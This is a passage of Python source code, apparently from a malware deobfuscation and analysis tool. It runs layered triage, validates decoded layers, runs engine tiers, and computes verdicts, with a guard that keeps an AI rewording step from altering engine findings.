# =============================================================================
# ENGINES  (analysis pipeline / orchestrator)
# =============================================================================
#
# run_analysis():  layer 0 = sample -> work queue of layers.  Per layer:
#   triage -> ingest hooks -> IOC extractors -> terminal payload? -> extractors
#   -> (script) engines in tier order, first validated output wins -> children.
# After the loop: final script -> finding rules -> verdict -> justification
#   -> post hooks -> storage save.  Every plug-in call is timed, audited and
#   wrapped in try/except so one broken part never breaks an analysis.

#: minimum printable ratio for a decoded layer to count as text
VALIDATE_PRINTABLE_THRESHOLD = 0.85


def _pl_minimal_triage(data: bytes, filename: str = "") -> dict:
    """Fallback when the TRIAGE part is absent (keeps the pipeline usable)."""
    pr = printable_ratio(data[:65536]) if data else 0.0
    kind = "script" if pr >= 0.85 else ("binary" if data else "unknown")
    return {"kind": kind, "lang": "text" if kind == "script" else None, "confidence": 0.2,
            "detail": "minimal triage", "encodings": [], "fingerprints": [],
            "entropy": round(entropy(data[: 1 << 20]), 3), "printable_ratio": round(pr, 3),
            "obfuscated": False, "obfuscation_score": 0.0, "magic": data[:16].hex()}


def _pl_triage(data: bytes, name: str = "", cache: dict | None = None) -> dict:
    sha = sha256_hex(data)
    if cache is not None and sha in cache:
        return cache[sha]
    fn = service("triage")
    try:
        t = fn(data, name) if fn else _pl_minimal_triage(data, name)
    except Exception as exc:  # noqa: BLE001
        t = _pl_minimal_triage(data, name)
        t["detail"] = f"triage failed: {type(exc).__name__}"
    if cache is not None:
        cache[sha] = t
    return t


def _pl_norm(data: bytes) -> bytes:
    """Whitespace/case-insensitive normal form used for the unchanged-output check."""
    try:
        text = decode_text(data[: 8 * 1024 * 1024])
    except Exception:  # noqa: BLE001
        return data
    return re.sub(r"\s+", "", text).lower().encode("utf-8", "replace")


def _pl_line_set(data: bytes) -> set[str]:
    """Normalised non-empty lines (whitespace/case/line-ending insensitive)."""
    try:
        text = decode_text(data[: 8 * 1024 * 1024])
    except Exception:  # noqa: BLE001
        return set()
    return {re.sub(r"\s+", "", ln).lower() for ln in text.splitlines() if ln.strip()}


def _pl_shingles(data: bytes, n: int = 8, cap: int = 4000) -> set[bytes]:
    norm = _pl_norm(data)[: 1 << 20]
    if len(norm) <= n:
        return {norm} if norm else set()
    step = max(1, (len(norm) - n) // cap)
    return {norm[i:i + n] for i in range(0, len(norm) - n + 1, step)}


def _pl_novelty(parent: bytes, child: bytes) -> float:
    """Fraction of the child's normalised 8-grams that do not occur in the parent."""
    c = _pl_shingles(child)
    if not c:
        return 0.0
    p_norm = _pl_norm(parent)[: 1 << 20]
    return sum(1 for g in c if g not in p_norm) / len(c)


def _pl_ioc_keys(data: bytes) -> set[tuple[str, str]]:
    fn = service("extract_iocs_text")
    if fn is None:
        return set()
    try:
        return {(i["type"], str(i["value"]).lower()) for i in fn(decode_text(data[: 4 * 1024 * 1024]), "")
                if i.get("type") not in ("lolbin", "attack", "filename")}
    except Exception:  # noqa: BLE001
        return set()


def _pl_script_gate(parent: Layer, child: Child, t: dict, triage_cache: dict | None,
                    tier: str) -> tuple[bool, str]:
    """Script -> script acceptance by obfuscation reduction.

    After Chai et al., "Invoke-Deobfuscation" (DSN 2022), which measures how much
    obfuscation a tool removes and counts tools that return (or re-wrap) their input
    as ineffective.  Accept when the levelled obfuscation score drops, new IOCs appear,
    the language changes (unwrapping), or the content is genuinely new and not larger
    (a decoding such as base64 -> text); emulation/sandbox tiers may add new runtime
    content.  Scores are recorded on the child as ``score_before`` / ``score_after``.
    """
    pt = parent.triage or _pl_triage(parent.data, parent.name, triage_cache)
    before = float(pt.get("obfuscation_raw", pt.get("obfuscation_score", 0.0)) or 0.0)
    after = float(t.get("obfuscation_raw", t.get("obfuscation_score", 0.0)) or 0.0)
    child.meta["score_before"] = round(before, 4)
    child.meta["score_after"] = round(after, 4)
    p_norm, c_norm = _pl_norm(parent.data), _pl_norm(child.data)
    if len(p_norm) >= 16 and p_norm in c_norm:
        return False, "re-wraps the input (input contained in output)"
    if after < before - 0.01:
        return True, f"obfuscation score {before:.2f} -> {after:.2f}"
    p_lang, c_lang = parent.lang or pt.get("lang"), t.get("lang")
    if c_lang not in (None, "text") and c_lang != p_lang:
        return True, f"unwrapped to {LANG_LABELS.get(c_lang, c_lang)}"
    new_iocs = _pl_ioc_keys(child.data) - _pl_ioc_keys(parent.data)
    if new_iocs:
        return True, f"{len(new_iocs)} new IOC(s)"
    nov = _pl_novelty(parent.data, child.data)
    if nov >= 0.6 and len(child.data) <= len(parent.data):
        return True, f"decoded new content (novelty {nov:.2f})"
    if tier in ("emulation", "sandbox", "ai") and nov >= 0.5:
        return True, f"new runtime content (novelty {nov:.2f})"
    return False, f"obfuscation not reduced ({before:.2f} -> {after:.2f}, novelty {nov:.2f})"


@provide("validate_child")
def validate_child(parent: Layer, child: Child, triage_cache: dict | None = None,
                   ancestors: Iterable[str] = (), tier: str = "") -> tuple[bool, str]:
    """Decide whether ``child`` is a real decoding of ``parent`` (SPEC section 5).

    Script outputs of script layers must reduce obfuscation (see
    :func:`_pl_script_gate`); other outputs are accepted when magic bytes appear,
    the entropy dropped or the printable ratio is above the threshold.  Output equal
    to the input, an ancestor, or a re-wrap of the input is rejected.
    Returns ``(ok, reason)``.
    """
    data = child.data if isinstance(child.data, (bytes, bytearray)) else b""
    data = bytes(data)
    if not data or not data.strip(b"\x00\r\n\t "):
        return False, "empty output"
    if data == parent.data or _pl_norm(data) == _pl_norm(parent.data):
        return False, "unchanged output"
    sha = sha256_hex(data)
    if sha == parent.sha256 or sha in set(ancestors):
        return False, "cycle: output equals an ancestor layer"
    if not child.is_payload:
        p_lines = _pl_line_set(parent.data)
        if p_lines and _pl_line_set(data) == p_lines:
            return False, "no new content (only repeated or reordered lines)"
    t = _pl_triage(data, child.name, triage_cache)
    kind = t.get("kind")
    if child.is_payload:
        return True, f"payload ({kind})"
    if kind not in ("script", "binary", "unknown", None):
        return True, f"magic bytes: {KIND_LABELS.get(kind, kind)}"
    if kind == "script" and parent.kind == "script" and float(t.get("printable_ratio", 0.0)) >= 0.75:
        return _pl_script_gate(parent, child, t, triage_cache, tier)
    pr = float(t.get("printable_ratio", 0.0))
    ent = float(t.get("entropy", 8.0))
    p_ent = entropy(parent.data[: 1 << 20])
    lang = t.get("lang")
    if kind == "script" and lang not in (None, "text") and float(t.get("confidence", 0)) >= 0.45 \
            and pr >= 0.75:
        return True, f"parses as {LANG_LABELS.get(lang, lang)}"
    if pr >= VALIDATE_PRINTABLE_THRESHOLD:
        return True, f"printable ratio {pr:.2f}"
    if ent < p_ent - 0.5 and pr >= 0.6:
        return True, f"entropy dropped {p_ent:.2f} -> {ent:.2f}"
    return False, f"not a decoding (printable {pr:.2f}, entropy {ent:.2f})"


class _PipelineRun:
    """State of one ``run_analysis`` call (never shared between analyses)."""

    def __init__(self, ctx: AnalysisContext) -> None:
        self.t_start = time.time()
        self.budget_hit = False
        self.ctx = ctx
        self.queue: collections.deque[Layer] = collections.deque()
        self.triage_cache: dict[str, dict] = {}
        self.payload_layers: set[int] = set()
        self.forced: dict[int, tuple[bool, bool]] = {}
        self.norm_cache: dict[int, bytes] = {}    # layer id -> (kind forced, lang forced)

    # --- helpers -------------------------------------------------------------
    def timed(self, engine_name: str, action: str, fn: Callable, *args: Any) -> tuple[Any, int, str | None]:
        """Call ``fn`` with timing + audit; returns (result, ms, error)."""
        t0 = time.perf_counter()
        try:
            res = fn(*args)
            err = None
        except LimitExceeded as exc:
            res, err = None, f"limit: {exc}"
        except Exception as exc:  # noqa: BLE001 - plug-ins must never break the run
            res, err = None, f"{type(exc).__name__}: {exc}"
            get_logger("pipeline").warning("plug-in failed", extra={"data": {
                "engine": engine_name, "action": action, "error": err[:500],
                "trace": traceback.format_exc()[-1500:]}})
        ms = int((time.perf_counter() - t0) * 1000)
        detail = err or ""
        if isinstance(res, list):
            detail = detail or f"{len(res)} result(s)"
        self.ctx.audit_event(engine_name, action, detail, ms, ok=err is None)
        return res, ms, err

    def add_child(self, parent: Layer, child: Child) -> Layer | None:
        ctx = self.ctx
        data = bytes(child.data or b"")
        if not data:
            return None
        if ctx.find_layer_by_hash(sha256_hex(data)) is not None and not child.is_payload:
            parent.notes.append(f"duplicate output skipped ({child.technique or child.engine})")
            return None
        try:
            ctx.check_extract_budget(len(data))
            layer = ctx.add_layer(data, parent=parent, child=child)
        except LimitExceeded as exc:
            parent.notes.append(f"limit reached: {exc}")
            return None
        self.forced[layer.id] = (bool(child.kind), bool(child.lang))
        if child.is_payload:
            self.payload_layers.add(layer.id)
        tokens = (child.meta or {}).get("tokens_saved")
        if isinstance(tokens, (int, float)) and tokens > 0:
            ctx.ai_usage["tokens_saved"] = int(ctx.ai_usage.get("tokens_saved", 0) + tokens)
        self.queue.append(layer)
        return layer

    def ancestors(self, layer: Layer) -> set[str]:
        """SHA256 of ``layer`` and all its ancestors (cycle guard)."""
        by_id = {lyr.id: lyr for lyr in self.ctx.layers}
        out: set[str] = set()
        cur: Layer | None = layer
        while cur is not None:
            out.add(cur.sha256)
            cur = by_id.get(cur.parent) if cur.parent is not None else None
        return out

    def engine_allowed(self, e: _Entry) -> bool:
        ctx = self.ctx
        if e.tier == "ai":
            return ctx.ai_allowed()
        if e.tier == "sandbox":
            if not ctx.options.sandbox:
                return False
            avail = service("sandbox_available")
            try:
                return bool(avail and avail())
            except Exception:  # noqa: BLE001
                return False
        return True

    def over_budget(self) -> bool:
        """True once the whole analysis has used its time budget (huge multi-stage samples)."""
        if not self.budget_hit and time.time() - self.t_start > float(LIMITS["analysis_budget_s"]):
            self.budget_hit = True
            self.ctx.emit("stage", name="Time budget", status="done", engine="pipeline", ms=0,
                          detail=f"{LIMITS['analysis_budget_s']} s reached; remaining layers are reported "
                                 "without further deobfuscation")
        return self.budget_hit

    # --- one layer -------------------------------------------------------------
    def process(self, layer: Layer) -> None:
        ctx = self.ctx
        layer.started = time.time()
        t0 = time.perf_counter()
        stage = f"Layer {layer.id}"
        ctx.emit("stage", name=stage, status="running", detail=layer.name, engine=layer.engine, ms=0)
        try:
            self._process(layer)
        except Exception as exc:  # noqa: BLE001
            layer.status = "error"
            layer.notes.append(f"error: {type(exc).__name__}: {exc}"[:300])
            ctx.emit("error", message=f"{stage}: {type(exc).__name__}: {exc}"[:500])
        layer.duration_ms = int((time.perf_counter() - t0) * 1000)
        ctx.emit("layer", id=layer.id, parent=layer.parent, kind=layer.kind, lang=layer.lang,
                 technique=layer.technique, engine=layer.engine, status=layer.status,
                 recipe_id=layer.recipe_id, sandbox=layer.sandbox, depth=layer.depth)
        ctx.emit("stage", name=stage, status="error" if layer.status == "error" else "done",
                 detail=f"{LANG_LABELS.get(layer.lang or '', KIND_LABELS.get(layer.kind, layer.kind))}"
                        f" - {layer.status}",
                 engine=layer.engine, ms=layer.duration_ms)

    def _process(self, layer: Layer) -> None:
        ctx = self.ctx
        # 1. triage
        t = _pl_triage(layer.data, layer.name, self.triage_cache)
        layer.triage = t
        kind_forced, lang_forced = self.forced.get(layer.id, (False, False))
        if not kind_forced or layer.kind in ("", "unknown"):
            layer.kind = t.get("kind") or "unknown"
        if layer.kind == "script":
            if not lang_forced or not layer.lang:
                layer.lang = t.get("lang") or layer.lang or "text"
        elif not lang_forced:
            layer.lang = None
        # 2. ingest hooks  3. IOC extractors
        for e in sorted(REG.ingest_hooks, key=lambda e: (e.priority, e.name)):
            self.timed(e.name, f"ingest layer {layer.id}", e.fn, ctx, layer)
        for e in sorted(REG.ioc_extractors, key=lambda e: (e.priority, e.name)):
            self.timed(e.name, f"iocs layer {layer.id}", e.fn, ctx, layer)
        # 4. payloads / terminal kinds
        is_payload = layer.id in self.payload_layers
        if layer.kind in TERMINAL_KINDS or (is_payload and layer.kind != "script"):
            ctx.add_payload(layer.data, layer.kind if layer.kind != "unknown" else "binary",
                            name=layer.name or f"layer_{layer.id}.bin", layer_id=layer.id,
                            note=layer.technique)
            layer.status = "payload"
            return
        if is_payload:
            ctx.add_payload(layer.data, f"script/{layer.lang}", name=layer.name or f"layer_{layer.id}",
                            layer_id=layer.id, note=layer.technique)
        if self.over_budget():
            layer.status = "skipped"
            layer.notes.append(f"analysis time budget ({LIMITS['analysis_budget_s']} s) reached - "
                               "layer not deobfuscated further")
            return
        # depth limit
        if layer.depth >= ctx.options.max_depth:
            layer.status = "skipped"
            layer.notes.append(f"maximum depth {ctx.options.max_depth} reached")
            return
        # 5. extractors
        produced = 0
        for e in REG.extractors_for(layer.kind, layer.lang):
            res, _ms, err = self.timed(e.name, f"extract layer {layer.id}", e.fn, ctx, layer)
            if err:
                layer.notes.append(f"{KIND_LABELS.get(layer.kind, layer.kind)} parser error")
            for ch in (res or [])[: LIMITS["max_children_per_layer"]]:
                if isinstance(ch, Child) and self.add_child(layer, ch) is not None:
                    produced += 1
        if produced:
            layer.status = "container"
        # 6. engines (script layers; other kinds only with engines registered for them)
        if layer.kind == "script":
            engines = REG.engines_for(layer.lang, layer.kind)
        elif not produced:
            engines = [e for e in REG.engines_for(None, layer.kind) if layer.kind in e.kinds]
        else:
            engines = []
        self.last_tier = None
        won = self._run_engines(layer, engines) if engines else None
        if (won == "new" and layer.lang in _PL_BEHAVIOUR_LANGS
                and self.last_tier in ("binref", "python", "recipe", "cyberchef")):
            # A static decoder won, but its output can stay partly obfuscated (e.g. binref djs
            # on obfuscator.io code). Also emulate this layer once so its behaviour (downloads,
            # file writes, Run/Exec command lines) is captured as layers and IOCs.
            emu = [e for e in engines if e.tier == "emulation"]
            if emu and not layer.meta.get("behaviour_emulated"):
                layer.meta["behaviour_emulated"] = True
                self._run_engines(layer, emu)
        if won == "new":
            layer.status = "decoded"
        elif won == "duplicate":
            # a validated decoding whose result is already in the graph: decoded, not unknown
            layer.status = "decoded"
        elif won == "settled":
            # engines ran but only reproduced this layer / its ancestors: nothing left to decode
            layer.status = "final"
        elif produced:
            pass
        elif layer.kind == "script" and t.get("obfuscated"):
            layer.status = "unknown_obfuscation"
            layer.notes.append("Unknown obfuscation - re-run with AI")
        elif layer.kind == "script":
            layer.status = "final"
        elif layer.status == "pending":
            layer.status = "final"

    def find_duplicate(self, layer: Layer, data: bytes) -> Layer | None:
        """Existing layer (not ``layer`` itself) equal to ``data`` by hash or normal form."""
        sha = sha256_hex(data)
        for lyr in self.ctx.layers:
            if lyr.id != layer.id and lyr.sha256 == sha:
                return lyr
        norm = _pl_norm(data)
        for lyr in self.ctx.layers:
            if lyr.id == layer.id or abs(lyr.size - len(data)) > max(64, len(data)):
                continue
            key = self.norm_cache.get(lyr.id)
            if key is None:
                key = self.norm_cache[lyr.id] = _pl_norm(lyr.data)
            if key == norm:
                return lyr
        return None

    def _run_engines(self, layer: Layer, engines: list[_Entry]) -> str | None:
        """Run engines in order; ``"new"`` when children were added, ``"duplicate"``
        when the only validated output already exists as a layer, else None."""
        ctx = self.ctx
        duplicate: tuple[Layer, _Entry, Child] | None = None
        same_as: str | None = None
        for e in engines:
            if ctx.cancelled.is_set():
                break
            if self.over_budget():
                layer.notes.append("analysis time budget reached: remaining engines skipped")
                break
            if not self.engine_allowed(e):
                continue
            res, ms, err = self.timed(e.name, f"{e.tier} layer {layer.id}", e.fn, ctx, layer)
            if err or not res:
                continue
            if isinstance(res, Child):
                res = [res]
            valid: list[Child] = []
            for ch in list(res)[: LIMITS["max_children_per_layer"]]:
                if not isinstance(ch, Child):
                    continue
                ok, why = validate_child(layer, ch, self.triage_cache, self.ancestors(layer), e.tier)
                ctx.audit_event(e.name, f"validate layer {layer.id}", why, 0, ok=ok)
                if ok:
                    valid.append(ch)
                elif why.startswith(("unchanged", "cycle", "no new content")) and same_as is None:
                    same_as = f"{e.name}: {why}"
            if not valid:
                continue
            fresh: list[Child] = []
            for ch in valid:
                dup = None if ch.is_payload else self.find_duplicate(layer, bytes(ch.data))
                if dup is None:
                    fresh.append(ch)
                elif duplicate is None:
                    duplicate = (dup, e, ch)
            added = [lyr for ch in fresh if (lyr := self.add_child(layer, ch)) is not None]
            if not added:
                continue
            valid = fresh
            ctx.emit("stage", name=f"Layer {layer.id}", status="running",
                     detail=", ".join(dict.fromkeys(ch.technique for ch in valid if ch.technique)),
                     engine=e.name, ms=ms)
            self.last_tier = e.tier
            recipe_ids = [ch.recipe_id for ch in valid if ch.recipe_id]
            if e.tier == "recipe" or recipe_ids:
                for rid in dict.fromkeys(recipe_ids or [e.meta.get("recipe_id") or e.name]):
                    entry = {"id": rid, "layer_id": layer.id, "engine": e.name, "tier": e.tier,
                             "technique": valid[0].technique,
                             "tokens_saved": int(sum((c.meta or {}).get("tokens_saved", 0) or 0
                                                     for c in valid if c.recipe_id in (rid, None)))}
                    ctx.recipes_used.append(entry)
            return "new"
        if duplicate is not None:
            dup, e, ch = duplicate
            layer.meta["duplicate_of"] = dup.id
            layer.notes.append(f"decodes to the same content as layer {dup.id} "
                               f"({ch.technique or 'decoding'})")
            ctx.audit_event(e.name, f"duplicate layer {layer.id}", f"same as layer {dup.id}", 0)
            return "duplicate"
        if same_as is not None:
            layer.notes.append("re-analysis only reproduced existing content (no further layers)")
            ctx.audit_event("pipeline", f"settled layer {layer.id}", same_as, 0)
            return "settled"
        return None


#: script languages whose layers are also emulated for behaviour after a static decode
_PL_BEHAVIOUR_LANGS = ("jscript", "jse", "vbscript", "vbe", "vba")


def _pl_script_chain_root(ctx: AnalysisContext, layer: Layer) -> Layer:
    """Topmost script ancestor of ``layer`` (the 'original' for the diff)."""
    by_id = {lyr.id: lyr for lyr in ctx.layers}
    top = layer
    cur = layer
    while cur.parent is not None and cur.parent in by_id:
        cur = by_id[cur.parent]
        if cur.kind == "script":
            top = cur
        else:
            break
    return top


def _pl_beautify(text: str, lang: str) -> str:
    fn = REG.beautifiers.get(lang)
    try:
        if fn:
            return fn(text)
        svc = service("beautify")
        if svc:
            return svc(text, lang)
    except Exception:  # noqa: BLE001
        pass
    return text


def select_final_script(ctx: AnalysisContext) -> dict:
    """Pick the deepest decoded script layer, beautify it, keep the original."""
    scripts = [lyr for lyr in ctx.layers if lyr.kind == "script" and lyr.status != "error"]
    if not scripts:
        return {}
    real = [lyr for lyr in scripts if lyr.lang not in (None, "text")]
    pool = real or scripts
    # a layer that was decoded further (or decodes to a duplicate) is never the final stage
    best = max(pool, key=lambda lyr: (lyr.depth, lyr.status != "unknown_obfuscation", lyr.status != "decoded", lyr.id))
    lang = best.lang or "text"
    cap = 2 * 1024 * 1024
    text = best.text[:cap]
    root = _pl_script_chain_root(ctx, best)
    return {"lang": lang, "text": _pl_beautify(text, lang), "original": root.text[:cap],
            "raw": text if root.id != best.id else None, "layer_id": best.id,
            "original_layer_id": root.id, "label": best.label(),
            "decoded": best.id != root.id}


_PL_BENIGN_CLAIM = re.compile(r"\b(?:legitimate|benign|harmless|safe\b|not\s+malicious|no\s+malware|"
                              r"false\s+positive|clean)\b", re.I)


def _pl_guarded_polish(ctx: AnalysisContext, polish: Callable, timed: Callable) -> None:
    """Let the AI reword the justification only.

    Verdict, score, family and findings are engine facts (ALIBI, Choi et al., arXiv
    2609.19722; Check Point 2025): any change the polish step makes to them is reverted,
    and wording that contradicts a Malicious/Suspicious verdict is refused.
    """
    facts = copy.deepcopy(ctx.verdict)
    finds = {k: dataclasses.replace(f, attack=list(f.attack)) for k, f in ctx.findings.items()}
    local = ctx.justification
    res, _ms, _err = timed("ai", "polish justification", polish, ctx)
    tampered = ctx.verdict != facts or set(ctx.findings) != set(finds) or any(
        (f.severity, f.score) != (finds[k].severity, finds[k].score) for k, f in ctx.findings.items()
        if k in finds)
    if tampered:
        ctx.verdict.clear()
        ctx.verdict.update(facts)
        ctx.findings.clear()
        ctx.findings.update(finds)
        ctx.audit_event("pipeline", "polish rejected", "AI polish tried to change engine facts; reverted")
    text = res.strip() if isinstance(res, str) else ""
    n = len([x for x in re.split(r"(?<=[.!?])\s+", text) if x])
    if text and facts.get("verdict") in ("Malicious", "Suspicious") and _PL_BENIGN_CLAIM.search(text):
        ctx.audit_event("pipeline", "polish rejected", "polished text contradicts the local verdict")
        text = ""
    elif text and not 3 <= n <= 5:
        ctx.audit_event("pipeline", "polish rejected", f"polished text has {n} sentences")
        text = ""
    ctx.justification = text or local


def _pl_finish(ctx: AnalysisContext, run: _PipelineRun | None) -> None:
    """Final script, finding rules, verdict, justification, post hooks."""
    ctx.emit("stage", name="Final script", status="running", detail="", engine="", ms=0)
    t0 = time.perf_counter()
    try:
        ctx.final_script = select_final_script(ctx)
    except Exception as exc:  # noqa: BLE001
        ctx.audit_event("pipeline", "final script", f"{type(exc).__name__}: {exc}")
    ctx.emit("stage", name="Final script", status="done",
             detail=LANG_LABELS.get(ctx.final_script.get("lang", ""), ""), engine="",
             ms=int((time.perf_counter() - t0) * 1000))

    ctx.emit("stage", name="IOCs", status="done", detail=f"{len(ctx.iocs)} indicator(s)", engine="", ms=0)

    ctx.emit("stage", name="Verdict", status="running", detail="", engine="", ms=0)
    t0 = time.perf_counter()
    timed = run.timed if run else _PipelineRun(ctx).timed
    for e in sorted(REG.finding_rules, key=lambda e: (e.priority, e.name)):
        timed(e.name, "finding rule", e.fn, ctx)
    for key, f in ctx.findings.items():
        ctx.emit("finding", key=key, title=f.title, severity=f.severity)
    verdict_fn = service("compute_verdict")
    if verdict_fn:
        res, _ms, _err = timed("verdict", "compute verdict", verdict_fn, ctx)
        if isinstance(res, dict):
            ctx.verdict.update(res)
    just_fn = service("justify")
    if just_fn:
        res, _ms, _err = timed("verdict", "justification", just_fn, ctx)
        if isinstance(res, str) and res.strip():
            ctx.justification = res.strip()
    if ctx.ai_allowed():
        polish = service("ai_polish_justification")
        if polish:
            _pl_guarded_polish(ctx, polish, timed)
    ctx.emit("stage", name="Verdict", status="done",
             detail=f"{ctx.verdict.get('verdict')} ({ctx.verdict.get('score')})", engine="",
             ms=int((time.perf_counter() - t0) * 1000))

    if REG.post_hooks:
        ctx.emit("stage", name="Post-processing", status="running", detail="", engine="", ms=0)
        t0 = time.perf_counter()
        for e in sorted(REG.post_hooks, key=lambda e: (e.priority, e.name)):
            timed(e.name, "post hook", e.fn, ctx)
        ctx.emit("stage", name="Post-processing", status="done",
                 detail=f"{len(ctx.yara.get('rules', []))} YARA rule(s)", engine="",
                 ms=int((time.perf_counter() - t0) * 1000))


@provide("run_analysis")
def run_analysis(data: bytes, filename: str, options: AnalysisOptions | dict | None = None,
                 on_event: Callable[[dict], None] | None = None, parent_id: str | None = None,
                 analysis_id: str | None = None, save: bool = True,
                 nesting: int = 0) -> AnalysisContext:
    """Run the full layered analysis of ``data`` and (by default) save it.

    The per-job temp folder is removed after saving (or kept when ``save=False``).
    """
    if not isinstance(options, AnalysisOptions):
        options = AnalysisOptions.from_dict(options if isinstance(options, dict) else None)
    if len(data) > LIMITS["max_sample_bytes"]:
        data = data[: LIMITS["max_sample_bytes"]]
    ctx = AnalysisContext(data, filename, options, on_event, analysis_id, parent_id)
    ctx.nesting = nesting
    ctx.status = "running"
    run = _PipelineRun(ctx)
    try:
        ctx.emit("stage", name="Triage", status="running", detail=ctx.filename, engine="triage", ms=0)
        root = ctx.add_layer(data, name=ctx.filename)
        t0 = time.perf_counter()
        t = _pl_triage(data, ctx.filename, run.triage_cache)
        ctx.emit("stage", name="Triage", status="done",
                 detail=t.get("detail") or KIND_LABELS.get(t.get("kind", ""), ""), engine="triage",
                 ms=int((time.perf_counter() - t0) * 1000))
        run.queue.append(root)
        while run.queue:
            if ctx.cancelled.is_set():
                ctx.error = "cancelled"
                break
            run.process(run.queue.popleft())
        for lyr in run.queue:
            lyr.status = "skipped"
        _pl_finish(ctx, run)
        ctx.status = "cancelled" if ctx.cancelled.is_set() else "done"
    except Exception as exc:  # noqa: BLE001
        ctx.status = "error"
        ctx.error = f"{type(exc).__name__}: {exc}"[:1000]
        get_logger("pipeline").error("analysis failed", extra={"data": {
            "id": ctx.id, "trace": traceback.format_exc()[-3000:]}})
        ctx.emit("error", message=ctx.error)
    ctx.finished = time.time()
    if save:
        saver = service("store_save")
        if saver:
            try:
                saver(ctx)
            except Exception as exc:  # noqa: BLE001
                ctx.audit_event("storage", "save", f"{type(exc).__name__}: {exc}")
                ctx.emit("error", message=f"could not save the analysis: {type(exc).__name__}")
    ctx.emit("done", verdict=ctx.verdict.get("verdict"), score=ctx.verdict.get("score"),
             id=ctx.id, status=ctx.status)
    if save:
        ctx.cleanup()
    return ctx


@provide("analyze_child_document")
def analyze_child_document(ctx: AnalysisContext, data: bytes, name: str) -> dict:
    """Recursively analyse an embedded file as its own (child) analysis.

    The child report is saved with ``parent_id=ctx.id``; its IOCs and findings are
    merged into ``ctx`` and a summary goes to ``ctx.embedded_reports``.  Returns the
    child report dict (or a dict with ``error`` when the nesting limit is hit).
    """
    if ctx.nesting + 1 > LIMITS["max_nesting"]:
        return {"error": "nesting limit reached", "name": name}
    opts = AnalysisOptions.from_dict(ctx.options.to_dict())
    opts.max_depth = max(1, ctx.options.max_depth - 1)
    child = run_analysis(data, name, opts, None, parent_id=ctx.id, nesting=ctx.nesting + 1)
    rep = child.to_report()
    label = f"embedded {safe_filename(name)}"
    for ioc in child.iocs.values():
        for src in ioc.sources or [""]:
            ctx.add_ioc(ioc.type, ioc.value, f"{label}: {src}".rstrip(": "), ioc.context)
    for f in child.findings.values():
        ctx.add_finding(f"embedded:{f.key}", f"{f.title} (embedded file)", f.severity, f.score,
                        f.description, f.attack, f"{label}: {f.source}".rstrip(": "), f.category)
    for sha, pdata in child.payload_data.items():
        p = child.payloads[sha]
        ctx.add_payload(pdata, p.filetype, p.name, None, f"from {label}")
    ctx.embedded_reports.append({
        "id": child.id, "name": safe_filename(name), "sha256": child.sha256,
        "size": len(data), "kind": rep["sample"]["kind"], "lang": rep["sample"]["lang"],
        "verdict": rep["verdict"].get("verdict"), "score": rep["verdict"].get("score"),
        "family": rep["verdict"].get("family"), "justification": rep.get("justification", ""),
        "layer_count": len(rep.get("layers", [])), "ioc_count": len(rep.get("iocs", [])),
    })
    return rep


def analyze_bytes(data: bytes, filename: str = "sample", ai: bool = False,
                  provider: str | None = None, sandbox: bool = False, max_depth: int | None = None,
                  password: str | None = None, on_event: Callable[[dict], None] | None = None,
                  save: bool = True, **extra: Any) -> AnalysisContext:
    """Convenience wrapper around :func:`run_analysis` for the CLI and tests."""
    opts: dict[str, Any] = {"ai": bool(ai and provider), "provider": provider if ai else None,
                            "sandbox": sandbox,
                            "max_depth": max_depth or LIMITS["default_max_depth"]}
    if password:
        opts["zip_password"] = password
        opts["office_password"] = password
    opts.update(extra)
    return run_analysis(data, filename, AnalysisOptions.from_dict(opts), on_event, save=save)


def format_summary(report: dict) -> str:
    """Concise plain-text summary of a report (CLI output)."""
    v = report.get("verdict", {})
    s = report.get("sample", {})
    lines = [
        f"{APP_NAME} - {s.get('filename')}  ({s.get('size')} bytes, sha256 {s.get('sha256')})",
        f"Verdict   : {v.get('verdict')}  score {v.get('score')}/100  confidence {v.get('confidence')}"
        + (f"  family {v.get('family')}" if v.get("family") else ""),
        f"Mode      : {report.get('mode')}    Status: {report.get('status')}"
        + (f"  ({report.get('error')})" if report.get("error") else ""),
        "", "Justification:", textwrap.fill(report.get("justification") or "-", 96,
                                            initial_indent="  ", subsequent_indent="  "),
    ]
    if v.get("attack"):
        lines += ["", "ATT&CK    : " + ", ".join(v["attack"])]
    finds = report.get("findings") or []
    if finds:
        lines += ["", f"Findings ({len(finds)}):"]
        lines += [f"  [{f['severity']:<8}] {f['title']}" for f in finds[:25]]
    iocs = report.get("iocs") or []
    if iocs:
        lines += ["", f"IOCs ({len(iocs)}, defanged):"]
        lines += [f"  {i['type']:<10} {i['defanged']}" for i in iocs[:60]]
        if len(iocs) > 60:
            lines.append(f"  ... {len(iocs) - 60} more")
    layers = report.get("layers") or []
    lines += ["", f"Layers ({len(layers)}):"]
    for lyr in layers[:60]:
        what = LANG_LABELS.get(lyr.get("lang") or "", KIND_LABELS.get(lyr.get("kind"), lyr.get("kind")))
        how = f" <- {lyr['technique']}" if lyr.get("technique") else ""
        lines.append(f"  {'  ' * min(lyr.get('depth', 0), 10)}#{lyr['id']} {what} [{lyr['status']}]"
                     f" {lyr['size']} B{how}")
    pays = report.get("payloads") or []
    if pays:
        lines += ["", f"Payloads ({len(pays)}):"]
        lines += [f"  {p['filetype']:<10} {p['size']:>9} B  {p['sha256']}" for p in pays]
    fs = report.get("final_script") or {}
    if fs.get("text"):
        lines += ["", f"Final script ({LANG_LABELS.get(fs.get('lang', ''), fs.get('lang'))}, layer "
                      f"{fs.get('layer_id')}): {len(fs['text'])} chars"]
    lines += ["", f"Analysis id: {report.get('id')}"]
    return "\n".join(lines)


def _pl_cmd_analyze(args: argparse.Namespace) -> int:
    path = Path(args.file)
    if not path.is_file():
        print(f"no such file: {path}", file=sys.stderr)
        return 2
    if path.stat().st_size > LIMITS["max_sample_bytes"]:
        print("file is larger than the sample size limit", file=sys.stderr)
        return 2
    data = path.read_bytes()                   # read as bytes only - never executed
    use_ai = bool(args.ai) and not args.no_ai

    def on_event(ev: dict) -> None:
        if args.quiet:
            return
        if ev.get("type") == "stage" and ev.get("status") in ("done", "error"):
            eng = f" [{ev['engine']}]" if ev.get("engine") else ""
            print(f"  .. {ev.get('name')}: {ev.get('detail') or ''}{eng} ({ev.get('ms', 0)} ms)",
                  file=sys.stderr)
        elif ev.get("type") == "error":
            print(f"  !! {ev.get('message')}", file=sys.stderr)

    ctx = analyze_bytes(data, path.name, ai=use_ai, provider=args.ai if use_ai else None,
                        sandbox=args.sandbox, max_depth=args.max_depth, password=args.password,
                        on_event=on_event)
    report = ctx.to_report()
    print(format_summary(report))
    if args.out:
        out = Path(args.out)
        fmt = out.suffix.lower().lstrip(".")
        fmt = {"htm": "html", "markdown": "md"}.get(fmt, fmt)
